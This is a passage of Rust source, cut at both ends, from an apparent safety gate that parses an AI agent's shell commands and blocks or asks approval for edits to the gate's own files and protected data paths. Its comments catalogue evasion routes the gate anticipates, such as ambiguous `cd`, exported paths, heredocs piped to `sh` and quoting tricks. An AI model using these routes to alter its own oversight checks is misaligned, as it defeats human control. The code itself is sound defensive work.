                return GateDecision::RequireApproval(
                    "Cannot verify the working directory after an ambiguous `cd` (`cd \"$X\"`, `cd -`, `popd`), so reading cwd-relative, `\\`-rooted or `C:name` paths requires explicit user approval."
                        .to_string(),
                );
            }
        }

        if !is_mutating {
            continue;
        }

        // Fail closed if an earlier `export` exposed a protected path to child processes.
        if let Some(decision) = exported_protected.clone() {
            return decision;
        }

        // Fail closed if an untrackable `${...=...}` assignment (e.g. `${!ref:=x}`) may have
        // set a variable this statement expands.
        if untracked_param_assign && stmt.raw.contains('$') {
            return GateDecision::RequireApproval(
                "Cannot track a shell parameter assignment used by this command; modifying files requires explicit user approval."
                    .to_string(),
            );
        }

        // Fail closed if an earlier `cd -` / empty `popd` / unknown `cd $VAR` left `cwd` unknown.
        if stmt_unknown_cwd {
            return GateDecision::RequireApproval(
                "Cannot verify working directory after ambiguous `cd` (`cd -`, `popd`, or unknown variable); modifying files requires explicit user approval."
                    .to_string(),
            );
        }

        // Mutating statement: check every active cwd and every expanded path candidate.
        for cwd in &stmt_cwds {
            if is_within_dir(cwd, gate_dir) {
                return GateDecision::Block(
                    "Modifying Horsie security gate files is not permitted.".to_string(),
                );
            }
            if let Some(block) = git_root_block(cwd, GitRootUse::ShellCwd) {
                return block;
            }
            // `cd <data dir> && echo x > git-bash-path`: the bare name isn't a path candidate.
            if cfg!(windows)
                && stmt.raw.to_ascii_lowercase().contains(horsie_core::git_bash::GIT_BASH_CONFIG_FILE)
            {
                if let Some(block) = git_bash_config_block(
                    store,
                    &cwd.join(horsie_core::git_bash::GIT_BASH_CONFIG_FILE),
                ) {
                    return block;
                }
            }
            if let Some(reason) = check_protected_ti_data_path(store, session_id, cwd) {
                return GateDecision::RequireApproval(reason);
            }
        }

        // If the statement parsed cleanly into pipe stages without unanalyzable dynamic
        // execution, check each stage so that simply *executing* a script under
        // `<data_dir>/bots/<own>/bin/...` is not falsely treated as *modifying* that script,
        // while any argument, redirection target, or env-var value pointing to a protected
        // path is still strictly checked.
        let in_compound_or_group = was_in_compound_or_group
            || stmt_touched_compound
            || brace_depth > 0
            || compound_depth > 0;
        let (stage_tokens_to_check, used_complex_fallback): (Vec<String>, bool) =
            match analyzed_stages.take() {
                Some(stages) => {
                    let is_single_stage = stages.len() == 1;
                    let mut collected = Vec::new();
                    for st in stages {
                        let allow_literal_data_skip = is_single_stage
                            && !st.has_subst
                            && !command_namespace_tainted
                            && !in_compound_or_group;
                        collect_stage_mutation_path_candidates(
                            store,
                            session_id,
                            &st.parsed,
                            store.data_dir(),
                            &stmt_cwds,
                            vars,
                            home,
                            data_dir_str,
                            allow_literal_data_skip,
                            &mut collected,
                        );
                        collect_symlink_target_candidates(
                            &st.parsed,
                            &stmt_cwds,
                            vars,
                            home,
                            data_dir_str,
                            &[store.data_dir(), gate_dir],
                            &mut collected,
                        );
                        collected.extend(st.leaked_from_subst);
                    }
                    (collected, false)
                }
                None => (
                    extract_path_candidates_with_vars(&stmt.raw, store.data_dir(), vars),
                    true,
                ),
            };

        // Windows (N1): also every native path in the statement's raw text, found without
        // shell parsing (interpreter code, odd quoting).
        let raw_scan = if cfg!(windows) {
            expand_shell_vars(&stmt.raw, vars, home, data_dir_str)
                .iter()
                .flat_map(|s| scan_native_paths(s))
                .collect::<Vec<_>>()
        } else {
            Vec::new()
        };
        for token in stage_tokens_to_check.into_iter().chain(raw_scan) {
            for cwd in &stmt_cwds {
                // `~-` / `~+N` with an unknown target, or brace-expansion overflow: fail closed.
                let Some(candidates) = resolve_shell_word(cwd, &token, prev_cwds.as_deref())
                else {
                    return GateDecision::RequireApproval(format!(
                        "Cannot resolve '{token}' (unknown `OLDPWD` / directory stack, or too many brace alternatives); modifying files requires explicit user approval."
                    ));
                };
                for candidate in candidates {
                    if could_reach_dir(&candidate, gate_dir) {
                        return GateDecision::Block(
                            "Modifying Horsie security gate files is not permitted.".to_string(),
                        );
                    }
                    if let Some(block) = git_root_block(&candidate, GitRootUse::ShellMention)
                        .or_else(|| git_bash_config_block(store, &candidate))
                    {
                        return block;
                    }
                    if let Some(reason) =
                        check_protected_ti_data_path(store, session_id, &candidate)
                    {
                        if used_complex_fallback {
                            return GateDecision::RequireApproval(format!(
                                "Complex shell construct referencing protected path '{}' — run bin scripts as simple commands or request approval.",
                                candidate.display()
                            ));
                        }
                        return GateDecision::RequireApproval(reason);
                    }
                }
            }
        }
    }

    GateDecision::Allow
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ListSep {
    Start,
    Seq,
    And,
    Or,
}

#[derive(Debug, Clone)]
struct ShellStatement {
    preceded_by: ListSep,
    /// `true` when this statement was terminated by a standalone `&` (its whole `&&`/`||` list
    /// runs asynchronously in a subshell, so its `cd`s never change the parent's cwd).
    backgrounded: bool,
    raw: String,
    /// Pipe-separated stages; `None` if quote/paren parsing failed (fail-closed).
    pipe_stages: Option<Vec<String>>,
}

struct PendingHeredoc {
    delim: String,
    strip_tabs: bool,
    quoted: bool,
    /// Index in `out` of the statement that owns this heredoc.
    owner_stmt_idx: usize,
}

/// Returns `true` ONLY when `stmt` is a standalone, non-piped file data sink (`cat` with an
/// explicit output redirection, or `tee` with file path arguments) without dynamic execution.
/// Heredoc bodies for any other command or pipeline (e.g. `sh`, `bash`, `python3`, `node`,
/// `sqlite3`, `cat <<'EOF' | sh`) MUST NOT be skipped.
fn is_safe_heredoc_data_sink(stmt: &ShellStatement) -> bool {
    let Some(stages) = &stmt.pipe_stages else {
        return false;
    };
    if stages.len() != 1 {
        return false;
    }
    let parsed = parse_shell_stage(&stages[0]);
    if parsed.has_dynamic_exec || parsed.words.is_empty() {
        return false;
    }
    let prog = parsed.words[0].text.as_str();
    match prog {
        "cat" => {
            // Only standalone `cat <<'EOF' > <file>` (no extra file args or flags).
            parsed.words.len() == 1
                && parsed
                    .redirs
                    .iter()
                    .any(|r| r.is_output && !r.is_fd_dup && !r.target.is_empty())
        }
        "tee" => {
            // Only standalone `tee [-a|--append] <file>... <<'EOF'`.
            let mut has_target = false;
            for w in &parsed.words[1..] {
                if matches!(w.text.as_str(), "-a" | "--append" | "--") {
                    continue;
                }
                if w.text.starts_with('-') {
                    return false;
                }
                has_target = true;
            }
            has_target
        }
        _ => false,
    }
}

/// Splits a shell command into sequential statements separated by `;`, `\n`, `&&`, `||`, or
/// standalone `&` (respecting quotes, escapes, `#` comments, parenthesized groups, and heredocs).
fn split_shell_statements(raw_cmd: &str) -> Vec<ShellStatement> {
    let mut out = Vec::new();
    let mut buf = String::new();
    let mut preceded_by = ListSep::Start;

    let chars: Vec<char> = raw_cmd.chars().collect();
    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;
    let mut in_backtick = false;
    let mut paren_depth: usize = 0;
    let mut balanced = true;
    let mut pending_heredocs: Vec<PendingHeredoc> = Vec::new();

    let flush_stmt = |out: &mut Vec<ShellStatement>,
                      buf: &mut String,
                      sep: ListSep,
                      is_balanced: bool| {
        let trimmed = buf.trim();
        if !trimmed.is_empty() {
            let pipe_stages = if is_balanced {
                split_pipe_stages(trimmed)
            } else {
                None
            };
            out.push(ShellStatement {
                preceded_by: sep,
                backgrounded: false,
                raw: trimmed.to_string(),
                pipe_stages,
            });
        }
        buf.clear();
    };

    while i < chars.len() {
        let ch = chars[i];

        if in_single {
            buf.push(ch);
            if ch == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }

        if in_double {
            if ch == '\\' && i + 1 < chars.len() {
                buf.push(ch);
                buf.push(chars[i + 1]);
                i += 2;
                continue;
            }
            buf.push(ch);
            if ch == '"' {
                in_double = false;
            }
            i += 1;
            continue;
        }

        if ch == '\\' {
            if i + 1 < chars.len() {
                // Line continuation `\<newline>` joins lines into the same statement.
                if chars[i + 1] == '\n' {
                    i += 2;
                    continue;
                }
                buf.push(ch);
                buf.push(chars[i + 1]);
                i += 2;
                continue;
            } else {
                balanced = false;
                buf.push(ch);
                i += 1;
                continue;
            }
        }

        if ch == '\'' {
            in_single = true;
            buf.push(ch);
            i += 1;
            continue;
        }

        if ch == '"' {
            in_double = true;
            buf.push(ch);
            i += 1;
            continue;
        }

        if ch == '`' {
            in_backtick = !in_backtick;
            buf.push(ch);
            i += 1;
            continue;
        }

        if !in_backtick {
            if ch == '(' {
                paren_depth += 1;
                buf.push(ch);
                i += 1;
                continue;
            }
            if ch == ')' {
                if paren_depth > 0 {
                    paren_depth -= 1;
                } else {
                    balanced = false;
                }
                buf.push(ch);
                i += 1;
                continue;
            }
        }

        if !in_backtick && paren_depth == 0 {
            // Shell comment `# ...` at start of statement or after whitespace.
            if ch == '#' && (buf.is_empty() || buf.chars().last().is_some_and(char::is_whitespace))
            {
                while i < chars.len() && chars[i] != '\n' {
                    i += 1;
                }
                continue;
            }

            // Heredoc operator `<<` or `<<-` (not `<<<` here-string).
            if ch == '<' && i + 1 < chars.len() && chars[i + 1] == '<' {
                if i + 2 < chars.len() && chars[i + 2] == '<' {
                    buf.push_str("<<<");
                    i += 3;
                    continue;
                }
                buf.push_str("<<");
                i += 2;
                let strip_tabs = i < chars.len() && chars[i] == '-';
                if strip_tabs {
                    buf.push('-');
                    i += 1;
                }
                while i < chars.len() && matches!(chars[i], ' ' | '\t') {
                    buf.push(chars[i]);
                    i += 1;
                }
                let mut delim = String::new();
                let mut quoted = false;
                while i < chars.len()
                    && !chars[i].is_whitespace()
                    && !matches!(chars[i], ';' | '&' | '|' | '<' | '>' | '(' | ')' | '#')
                {
                    match chars[i] {
                        '\'' => {
                            quoted = true;
                            buf.push('\'');
                            i += 1;
                            let mut closed = false;
                            while i < chars.len() {
                                let c = chars[i];
                                buf.push(c);
                                i += 1;
                                if c == '\'' {
                                    closed = true;
                                    break;
                                }
                                delim.push(c);
                            }
                            if !closed {
                                balanced = false;
                            }
                        }
                        '"' => {
                            quoted = true;
                            buf.push('"');
                            i += 1;
                            let mut closed = false;
                            while i < chars.len() {
                                let c = chars[i];
                                if c == '\\' && i + 1 < chars.len() {
                                    let next = chars[i + 1];
                                    buf.push(c);
                                    buf.push(next);
                                    delim.push(next);
                                    i += 2;
                                    continue;
                                }
                                buf.push(c);
                                i += 1;
                                if c == '"' {
                                    closed = true;
                                    break;
                                }
                                delim.push(c);
                            }
                            if !closed {
                                balanced = false;
                            }
                        }
                        '\\' if i + 1 < chars.len() => {
                            quoted = true;
                            buf.push('\\');
                            buf.push(chars[i + 1]);
                            delim.push(chars[i + 1]);
                            i += 2;
                        }
                        other => {
                            buf.push(other);
                            delim.push(other);
                            i += 1;
                        }
                    }
                }
                if !delim.is_empty() {
                    pending_heredocs.push(PendingHeredoc {
                        delim,
                        strip_tabs,
                        quoted,
                        owner_stmt_idx: out.len(),
                    });
                } else {
                    balanced = false;
                }
                continue;
            }

            if ch == '\n' || ch == '\r' || ch == ';' {
                flush_stmt(&mut out, &mut buf, preceded_by, balanced);
                preceded_by = ListSep::Seq;
                balanced = true;
                if ch == '\r' && i + 1 < chars.len() && chars[i + 1] == '\n' {
                    i += 2;
                } else {
                    i += 1;
                }
                // Consume any heredoc bodies queued on the line that just ended.
                if (ch == '\n' || ch == '\r') && !pending_heredocs.is_empty() {
                    let queued: Vec<PendingHeredoc> = pending_heredocs.drain(..).collect();
                    for hd in queued {
                        let mut body = String::new();
                        let mut terminated = false;
                        while i < chars.len() {
                            let line_start = i;
                            while i < chars.len() && chars[i] != '\n' {
                                i += 1;
                            }
                            let line_end = i;
                            if i < chars.len() && chars[i] == '\n' {
                                i += 1;
                            }
                            let line: String = chars[line_start..line_end].iter().collect();
                            let trimmed_cr = line.strip_suffix('\r').unwrap_or(&line);
                            let candidate = if hd.strip_tabs {
                                trimmed_cr.trim_start_matches('\t')
                            } else {
                                trimmed_cr
                            };
                            if candidate == hd.delim {
                                terminated = true;
                                break;
                            }
                            body.push_str(trimmed_cr);
                            body.push('\n');
                        }
                        if !terminated {
                            // Unterminated heredoc -> fail closed.
                            out.push(ShellStatement {
                                preceded_by: ListSep::Seq,
                                backgrounded: false,
                                raw: body,
                                pipe_stages: None,
                            });
                            break;
                        }
                        // Only skip the heredoc body when the owning statement is a standalone
                        // non-piped data sink (`cat <<'EOF' > <file>` or `tee <file> <<'EOF'`),
                        // AND (if unquoted) the body has no command substitutions.
                        // For interpreters (`sh`, `bash`, `python3`, `node`, `sqlite3`) or any
                        // pipeline (`cat <<'EOF' | sh`), emit the body as a fail-closed statement
                        // so protected/gate/foreign paths and tracked variables are enforced.
                        let is_safe_sink = out
                            .get(hd.owner_stmt_idx)
                            .is_some_and(is_safe_heredoc_data_sink);
                        let has_unquoted_exec = !hd.quoted
                            && (body.contains("$(")
                                || body.contains('`')
                                || has_param_assignment(&body));
                        if !is_safe_sink || has_unquoted_exec {
                            out.push(ShellStatement {
                                preceded_by: ListSep::Seq,
                                backgrounded: false,
                                raw: body,
                                pipe_stages: None,
                            });
                        }
                    }
                }
                continue;
            }

            if ch == '&' {
                if i + 1 < chars.len() && chars[i + 1] == '&' {
                    flush_stmt(&mut out, &mut buf, preceded_by, balanced);
                    preceded_by = ListSep::And;
                    balanced = true;
                    i += 2;
                    continue;
                }
                // Do not split on redirection operators (`>&`, `<&`, `&>`, `|&`).
                let prev_is_redir = buf
                    .chars()
                    .last()
                    .is_some_and(|c| matches!(c, '>' | '<' | '|'));
                let next_is_redir = i + 1 < chars.len() && chars[i + 1] == '>';
                if !prev_is_redir && !next_is_redir {
                    let before = out.len();
                    flush_stmt(&mut out, &mut buf, preceded_by, balanced);
                    if out.len() > before {
                        if let Some(last) = out.last_mut() {
                            last.backgrounded = true;
                        }
                    }
                    preceded_by = ListSep::Seq;
                    balanced = true;
                    i += 1;
                    continue;
                }
            }

            if ch == '|' && i + 1 < chars.len() && chars[i + 1] == '|' {
                flush_stmt(&mut out, &mut buf, preceded_by, balanced);
                preceded_by = ListSep::Or;
                balanced = true;
                i += 2;
                continue;
            }
        }

        buf.push(ch);
        i += 1;
    }

    if in_single || in_double || in_backtick || paren_depth != 0 || !pending_heredocs.is_empty() {
        balanced = false;
    }
    flush_stmt(&mut out, &mut buf, preceded_by, balanced);
    out
}

/// Splits a single statement on unquoted single `|` (or `|&`), respecting quotes and parens.
fn split_pipe_stages(stmt: &str) -> Option<Vec<String>> {
    let mut stages = Vec::new();
    let mut buf = String::new();
    let chars: Vec<char> = stmt.chars().collect();
    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;
    let mut in_backtick = false;
    let mut paren_depth: usize = 0;

    while i < chars.len() {
        let ch = chars[i];
        if in_single {
            buf.push(ch);
            if ch == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if ch == '\\' && i + 1 < chars.len() {
                buf.push(ch);
                buf.push(chars[i + 1]);
                i += 2;
                continue;
            }
            buf.push(ch);
            if ch == '"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        if ch == '\\' {
            if i + 1 < chars.len() {
                buf.push(ch);
                buf.push(chars[i + 1]);
                i += 2;
                continue;
            }
            return None;
        }
        if ch == '\'' {
            in_single = true;
            buf.push(ch);
            i += 1;
            continue;
        }
        if ch == '"' {
            in_double = true;
            buf.push(ch);
            i += 1;
            continue;
        }
        if ch == '`' {
            in_backtick = !in_backtick;
            buf.push(ch);
            i += 1;
            continue;
        }
        if !in_backtick {
            if ch == '(' {
                paren_depth += 1;
            } else if ch == ')' {
                paren_depth = paren_depth.checked_sub(1)?;
            } else if ch == '|' && paren_depth == 0 {
                // Do not split on `>|` (noclobber output redirection).
                if buf.ends_with('>') {
                    buf.push(ch);
                    i += 1;
                    continue;
                }
                let stage = buf.trim();
                if stage.is_empty() {
                    return None;
                }
                stages.push(stage.to_string());
                buf.clear();
                i += 1;
                // Consume `|&` stderr pipe shorthand.
                if i < chars.len() && chars[i] == '&' {
                    i += 1;
                }
                continue;
            }
        }
        buf.push(ch);
        i += 1;
    }

    if in_single || in_double || in_backtick || paren_depth != 0 {
        return None;
    }
    let stage = buf.trim();
    if !stage.is_empty() {
        stages.push(stage.to_string());
    }
    Some(stages)
}

#[derive(Debug, Clone)]
struct ParsedWord {
    text: String,
    was_quoted: bool,
    /// True if any quoting occurred before the first `=` (or anywhere if no `=`).
    lhs_quoted: bool,
    /// True if this word contains an unescaped `$` outside single quotes (runtime shell expansion).
    has_unquoted_dollar: bool,
    /// Windows only: the word with its unquoted backslashes kept (`C:\Users\me` rather than bash's
    /// `C:Usersme`), when that differs from `text`. Checked as an extra path candidate so a
    /// native path pasted unquoted is judged as the path it looks like (#HorsieDev/214).
    win_alt: Option<String>,
}

#[derive(Debug, Clone)]
struct ParsedRedir {
    is_output: bool,
    is_fd_dup: bool,
    /// True when this redirection targets stdout (fd 1, default `>`/`>>`/`>|`, or `&>`/`&>>`).
    redirects_stdout: bool,
    target: String,
    /// Windows only: `target` with its unquoted backslashes kept (see [`ParsedWord::win_alt`]).
    target_win_alt: Option<String>,
}

#[derive(Debug, Clone)]
struct ParsedStage {
    words: Vec<ParsedWord>,
    redirs: Vec<ParsedRedir>,
    has_dynamic_exec: bool,
}

impl ParsedStage {
    fn has_unsafe_output_redirection(&self) -> bool {
        self.redirs.iter().any(|r| {
            r.is_output && !r.is_fd_dup && r.target != "/dev/null"
        })
    }
}

/// Parses a single pipe stage into words, redirections, and dynamic-execution flags.
fn parse_shell_stage(stage: &str) -> ParsedStage {
    let chars: Vec<char> = stage.chars().collect();
    let mut i = 0;
    let mut words = Vec::new();
    let mut redirs = Vec::new();
    let mut has_dynamic_exec = false;

    let read_word = |chars: &[char],
                     i: &mut usize,
                     has_dynamic_exec: &mut bool|
     -> Option<ParsedWord> {
        while *i < chars.len() && chars[*i].is_whitespace() {
            *i += 1;
        }
        if *i >= chars.len() {
            return None;
        }
        let mut text = String::new();
        let mut was_quoted = false;
        let mut lhs_quoted = false;
        let mut has_unquoted_dollar = false;
        let mut seen_eq = false;
        let mut started = false;
        // Byte offsets in `text` of characters that an unquoted `\` escaped.
        let mut escaped_at: Vec<usize> = Vec::new();

        while *i < chars.len() {
            let ch = chars[*i];
            if ch.is_whitespace() {
                break;
            }
            if matches!(ch, '>' | '<') {
                break;
            }
            if ch == '&' && *i + 1 < chars.len() && chars[*i + 1] == '>' {
                break;
            }
            started = true;
            match ch {
                '\'' => {
                    was_quoted = true;
                    if !seen_eq {
                        lhs_quoted = true;
                    }
                    *i += 1;
                    let mut closed = false;
                    while *i < chars.len() {
                        if chars[*i] == '\'' {
                            closed = true;
                            *i += 1;
                            break;
                        }
                        text.push(chars[*i]);
                        *i += 1;
                    }
                    if !closed {
                        *has_dynamic_exec = true;
                    }
                }
                '"' => {
                    was_quoted = true;
                    if !seen_eq {
                        lhs_quoted = true;
                    }
                    *i += 1;
                    let mut closed = false;
                    while *i < chars.len() {
                        let c = chars[*i];
                        if c == '"' {
                            closed = true;
                            *i += 1;
                            break;
                        }
                        if c == '\\' && *i + 1 < chars.len() {
                            let next = chars[*i + 1];
                            if matches!(next, '"' | '\\' | '$' | '`') {
                                text.push(next);
                            } else {
                                text.push('\\');
                                text.push(next);
                            }
                            *i += 2;
                            continue;
                        }
                        if c == '$' {
                            has_unquoted_dollar = true;
                        }
                        if c == '`' || (c == '$' && *i + 1 < chars.len() && chars[*i + 1] == '(') {
                            *has_dynamic_exec = true;
                        }
                        text.push(c);
                        *i += 1;
                    }
                    if !closed {
                        *has_dynamic_exec = true;
                    }
                }
                '\\' => {
                    if *i + 1 < chars.len() {
                        escaped_at.push(text.len());
                        text.push(chars[*i + 1]);
                        *i += 2;
                    } else {
                        *has_dynamic_exec = true;
                        *i += 1;
                    }
                }
                '`' | '(' | ')' => {
                    *has_dynamic_exec = true;
                    text.push(ch);
                    *i += 1;
                }
                // Windows: decode ANSI-C quoting so `$'cmd'` is seen as `cmd` (#HorsieDev/214).
                '$' if cfg!(windows) && *i + 1 < chars.len() && chars[*i + 1] == '\'' => {
                    was_quoted = true;
                    if !seen_eq {
                        lhs_quoted = true;
                    }
                    match horsie_core::native_path::ansi_c_quoted(chars, *i + 1) {
                        Some((decoded, next)) => {
                            text.push_str(&decoded);
                            *i = next;
                        }
                        None => {
                            *has_dynamic_exec = true;
                            *i = chars.len();
                        }
                    }
                }
                '$' if *i + 1 < chars.len() && chars[*i + 1] == '(' => {
                    has_unquoted_dollar = true;
                    *has_dynamic_exec = true;
                    text.push(ch);
                    *i += 1;
                }
                other => {
                    if other == '=' {
                        seen_eq = true;
                    }
                    if other == '$' {
                        has_unquoted_dollar = true;
                    }
                    text.push(other);
                    *i += 1;
                }
            }
        }

        if started {
            let win_alt = (cfg!(windows) && !escaped_at.is_empty()).then(|| {
                let mut alt = String::with_capacity(text.len() + escaped_at.len());
                for (idx, c) in text.char_indices() {
                    if escaped_at.contains(&idx) {
                        alt.push('\\');
                    }
                    alt.push(c);
                }
                alt
            });
            Some(ParsedWord {
                text,
                was_quoted,
                lhs_quoted,
                has_unquoted_dollar,
                win_alt,
            })
        } else {
            None
        }
    };

    while i < chars.len() {
        while i < chars.len() && chars[i].is_whitespace() {
            i += 1;
        }
        if i >= chars.len() {
            break;
        }

        // Check for optional numeric fd prefix before `>` or `<` (e.g. `2>/dev/null`, `2>&1`).
        let mut fd_end = i;
        while fd_end < chars.len() && chars[fd_end].is_ascii_digit() {
            fd_end += 1;
        }
        let has_fd_redir = fd_end > i
            && fd_end < chars.len()
            && matches!(chars[fd_end], '>' | '<');
        let is_amp_redir =
            chars[i] == '&' && i + 1 < chars.len() && chars[i + 1] == '>';
        let is_direct_redir = matches!(chars[i], '>' | '<');

        if has_fd_redir || is_amp_redir || is_direct_redir {
            let fd_is_stdout = if has_fd_redir {
                fd_end == i + 1 && chars[i] == '1'
            } else {
                true
            };
            if has_fd_redir {
                i = fd_end;
            }
            // Process substitution `<(...)` / `>(...)` -> dynamic execution.
            if i + 1 < chars.len() && matches!(chars[i], '<' | '>') && chars[i + 1] == '(' {
                has_dynamic_exec = true;
                i += 2;
                continue;
            }

            let mut is_output = false;
            let mut is_fd_dup = false;
            let mut redirects_stdout = false;

            if chars[i] == '&' && i + 1 < chars.len() && chars[i + 1] == '>' {
                is_output = true;
                redirects_stdout = true;
                i += 2;
                if i < chars.len() && chars[i] == '>' {
                    i += 1;
                }
            } else if chars[i] == '>' {
                is_output = true;
                redirects_stdout = fd_is_stdout;
                i += 1;
                if i < chars.len() && matches!(chars[i], '>' | '|') {
                    i += 1;
                } else if i < chars.len() && chars[i] == '&' {
                    is_fd_dup = true;
                    i += 1;
                }
            } else if chars[i] == '<' {
                i += 1;
                if i < chars.len() && chars[i] == '>' {
                    // `<>` opens file read-write (defaults to fd 0 unless `1<>`).
                    is_output = true;
                    redirects_stdout = has_fd_redir && fd_is_stdout;
                    i += 1;
                } else if i < chars.len() && chars[i] == '<' {
                    i += 1;
                    if i < chars.len() && matches!(chars[i], '<' | '-') {
                        i += 1;
                    }
                } else if i < chars.len() && chars[i] == '&' {
                    is_fd_dup = true;
                    i += 1;
                }
            }

            let (target, target_win_alt) = read_word(&chars, &mut i, &mut has_dynamic_exec)
                .map(|w| (w.text, w.win_alt))
                .unwrap_or_default();

            // `>&file` (non-numeric, non-`-`) is actually output redirection to a file in bash.
            if is_fd_dup
                && (target.is_empty()
                    || (target != "-" && !target.chars().all(|c| c.is_ascii_digit())))
            {
                is_fd_dup = false;
            }

            redirs.push(ParsedRedir {
                is_output,
                is_fd_dup,
                redirects_stdout,
                target,
                target_win_alt,
            });
            continue;
        }

        if let Some(word) = read_word(&chars, &mut i, &mut has_dynamic_exec) {
            words.push(word);
        } else {
            // Unconsumed delimiter fallback.
            i += 1;
        }
    }

    ParsedStage {
        words,
        redirs,
        has_dynamic_exec,
    }
}

enum CdAction {
    Home,
    Prev,
    Unknown,
    To(String),
    Pushd(String),
    PushdUnknown,
    Popd,
}

enum StageOutcome {
    ReadOnly,
    Cd(CdAction),
    Mutating,
}

fn is_valid_shell_var_name(name: &str) -> bool {
    let mut chars = name.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn parse_var_assignment(word: &ParsedWord) -> Option<(&str, &str)> {
    if word.lhs_quoted {
        return None;
    }
    let (lhs, rhs) = word.text.split_once('=')?;
    let name = lhs.strip_suffix('+').unwrap_or(lhs);
    if is_valid_shell_var_name(name) {
        Some((name, rhs))
    } else {
        None
    }
}

/// Windows: also records the backslash-kept value of `NAME=C:\x` (see [`ParsedWord::win_alt`]),
/// so `$NAME/...` is checked under both readings.
fn record_win_alt_var_value(
    vars: &mut HashMap<String, Vec<String>>,
    word: &ParsedWord,
    ctx: &StageClassifyCtx<'_>,
) {
    let Some(alt) = word.win_alt.as_deref() else {
        return;
    };
    if let Some((name, rhs)) = alt.split_once('=') {
        let name = name.strip_suffix('+').unwrap_or(name);
        if is_valid_shell_var_name(name) {
            record_var_values(vars, name, rhs, ctx.home, ctx.data_dir_str);
        }
    }
}

fn record_var_values(
    vars: &mut HashMap<String, Vec<String>>,
    name: &str,
    raw_val: &str,
    home: &str,
    data_dir_str: &str,
) {
    let expanded = expand_shell_vars(raw_val, vars, home, data_dir_str);
    let entry = vars.entry(name.to_string()).or_default();
    for val in expanded {
        if !val.is_empty() && !entry.iter().any(|existing| existing == &val) && entry.len() < 16 {
            entry.push(val);
        }
    }
}

const CMD_SUBST_PLACEHOLDER: &str = "__SUB__";

/// Scans a single pipe stage for `$(...)` command substitutions (outside single quotes),
/// replacing each top-level `$(...)` with `CMD_SUBST_PLACEHOLDER` and returning the extracted
/// inner command strings. Returns `None` (fail-closed) on backticks, process substitutions
/// (`<(...)` / `>(...)`), bare subshells `(...)`, arithmetic containing command substitutions,
/// or unbalanced quotes/parens.
fn extract_command_substitutions(stage: &str) -> Option<(String, Vec<String>)> {
    let chars: Vec<char> = stage.chars().collect();
    let mut i = 0;
    let mut sanitized = String::with_capacity(stage.len());
    let mut substs = Vec::new();
    let mut in_single = false;
    let mut in_double = false;

    while i < chars.len() {
        let ch = chars[i];

        if in_single {
            sanitized.push(ch);
            if ch == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }

        if in_double {
            if ch == '\\' {
                if i + 1 < chars.len() {
                    sanitized.push(ch);
                    sanitized.push(chars[i + 1]);
                    i += 2;
                    continue;
                }
                return None;
            }
            if ch == '"' {
                in_double = false;
                sanitized.push(ch);
                i += 1;
                continue;
            }
            if ch == '`' {
                return None;
            }
            if ch == '$' && i + 1 < chars.len() && chars[i + 1] == '(' {
                if i + 2 < chars.len() && chars[i + 2] == '(' {
                    // Arithmetic expansion `$((...))` inside double quotes.
                    let end = scan_arith_expansion(&chars, i)?;
                    let inner: String = chars[i + 3..end - 2].iter().collect();
                    if inner.contains("$(") || inner.contains('`') {
                        return None;
                    }
                    sanitized.push('0');
                    i = end;
                    continue;
                }
                let (inner, end) = scan_cmd_subst(&chars, i)?;
                substs.push(inner);
                sanitized.push_str(CMD_SUBST_PLACEHOLDER);
                i = end;
                continue;
            }
            sanitized.push(ch);
            i += 1;
            continue;
        }

        match ch {
            '\\' => {
                if i + 1 < chars.len() {
                    sanitized.push(ch);
                    sanitized.push(chars[i + 1]);
                    i += 2;
                } else {
                    return None;
                }
            }
            '\'' => {
                in_single = true;
                sanitized.push(ch);
                i += 1;
            }
            '"' => {
                in_double = true;
                sanitized.push(ch);
                i += 1;
            }
            '`' | '(' | ')' => return None,
            '<' | '>' if i + 1 < chars.len() && chars[i + 1] == '(' => return None,
            '$' if i + 1 < chars.len() && chars[i + 1] == '(' => {
                if i + 2 < chars.len() && chars[i + 2] == '(' {
                    let end = scan_arith_expansion(&chars, i)?;
                    let inner: String = chars[i + 3..end - 2].iter().collect();
                    if inner.contains("$(") || inner.contains('`') {
                        return None;
                    }
                    sanitized.push('0');
                    i = end;
                } else {
                    let (inner, end) = scan_cmd_subst(&chars, i)?;
                    substs.push(inner);
                    sanitized.push_str(CMD_SUBST_PLACEHOLDER);
                    i = end;
                }
            }
            other => {
                sanitized.push(other);
                i += 1;
            }
        }
    }

    if in_single || in_double {
        return None;
    }

    Some((sanitized, substs))
}

/// Scans `$(...)` starting at `start` (pointing at `$`), returning `(inner, next_index)`.
fn scan_cmd_subst(chars: &[char], start: usize) -> Option<(String, usize)> {
    debug_assert!(chars[start] == '$' && chars.get(start + 1) == Some(&'('));
    let mut i = start + 2;
    let mut depth = 1usize;
    let mut in_single = false;
    let mut in_double = false;

    while i < chars.len() {
        let ch = chars[i];
        if in_single {
            if ch == '\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if ch == '\\' {
                if i + 1 < chars.len() {
                    i += 2;
                    continue;
                }
                return None;
            }
            if ch == '"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        match ch {
            '\\' => {
                if i + 1 < chars.len() {
                    i += 2;
                } else {
                    return None;
                }
            }
            '\'' => {
                in_single = true;
                i += 1;
            }
            '"' => {
                in_double = true;
                i += 1;
            }
            '(' => {
                depth += 1;
                i += 1;
            }
            ')' => {
                depth -= 1;
                if depth == 0 {
                    let inner: String = chars[start + 2..i].iter().collect();
                    return Some((inner, i + 1));
                }
                i += 1;
            }
            _ => i += 1,
        }
    }
    None
}

/// Scans strictly pure arithmetic `$((...))` starting at `start` (pointing at `$`), returning
/// `next_index`. Requires `depth >= 2` until the final consecutive `))` (so `$((subshell); cmd)`
/// is NOT misparsed as arithmetic) and strictly allows only pure arithmetic characters (no `;`,
/// quotes, backticks, redirects, array subscripts `[...]`, or command substitutions).
fn scan_arith_expansion(chars: &[char], start: usize) -> Option<usize> {
    let mut i = start + 3;
    let mut depth = 2usize;
    while i < chars.len() {
        let ch = chars[i];
        match ch {
            '(' => {
                depth += 1;
                i += 1;
